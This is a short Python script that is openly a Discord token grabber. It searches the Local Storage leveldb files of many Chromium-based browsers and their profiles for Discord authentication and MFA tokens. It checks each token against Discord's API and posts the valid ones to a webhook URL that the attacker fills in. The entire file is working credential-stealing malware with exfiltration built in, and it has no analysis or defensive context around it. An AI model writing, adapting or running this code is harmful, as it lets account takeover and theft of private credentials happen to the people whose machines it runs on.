import os, re, requests


regexs = [r'[\w-]{24,29}\.[\w-]{6,7}\.[\w-]{24,110}', r'mfa\.[\w-]{80,93}']
LOCAL = os.getenv("LOCALAPPDATA")
ROAMING = os.getenv("APPDATA")
URL = "%PUT_HERE_WEBHOOK%"
PATHS = {
    'Brave': LOCAL + '\\BraveSoftware\\Brave-Browser\\User Data',
    'Chrome': LOCAL + '\\Google\\Chrome\\User Data',
    'Chrome SxS': LOCAL + '\\Google\\Chrome SxS\\User Data',
    'Edge': LOCAL + '\\Microsoft\\Edge\\User Data',
    'Opera': ROAMING + '\\Opera Software\\Opera Stable',
    'Opera GX': ROAMING + '\\Opera Software\\Opera GX Stable',
    'Vivaldi': LOCAL + '\\Vivaldi\\User Data',
    'Yandex': LOCAL + '\\Yandex\\YandexBrowser\\User Data',
    'Amigo': LOCAL + '\\Amigo\\User Data',
    'Torch': LOCAL + '\\Torch\\User Data',
    'Kometa': LOCAL + '\\Kometa\\User Data',
    'Orbitum': LOCAL + '\\Orbitum\\User Data',
    'CentBrowser': LOCAL + '\\CentBrowser\\User Data',
    '7Star': LOCAL + '\\7Star\\7Star\\User Data',
    'Sputnik': LOCAL + '\\Sputnik\\Sputnik\\User Data',
    'Epic Privacy Browser': LOCAL + '\\Epic Privacy Browser\\User Data',
    'Uran': LOCAL + '\\uCozMedia\\Uran\\User Data',
    'Iridium': LOCAL + '\\Iridium\\User Data'
}


def upload_token(webhook, token):
    payload = {
        "embeds": [
            {
                "title": "Discord Token Grabber",
                "fields": [
                    {
                        "name": "`Token`",
                        "value": f"{token}",
                        "inline": False
                    }
                ]
            }
        ]
    }

    response = requests.post(webhook, json=payload)

def get_tokens(path):
    path += '\\Local Storage\\leveldb'
    for ldb in os.listdir(path):
        ldb_path = os.path.join(path, ldb)
        if not ldb.endswith(('ldb', 'log')):
            continue
        with open(ldb_path, 'rb') as f:
            readed = f.read().decode('utf-8', errors='ignore')
        for regex in regexs:
            for token in re.findall(regex, readed):
                response = requests.get("https://discord.com/api/v10/users/@me", headers={"Authorization": token})
                if response.status_code in (200, 204):
                   upload_token(URL, token)


for BROWSER in PATHS.items():
    path = os.path.join(BROWSER[1], "Default")
    if os.path.isdir(path):
        get_tokens(path)
    else:
        pass
    for i in range(1,15):
        path = os.path.join(BROWSER[1], f"Profile {i}")
        if os.path.isdir(path):
            get_tokens(path)
        else:
            pass 
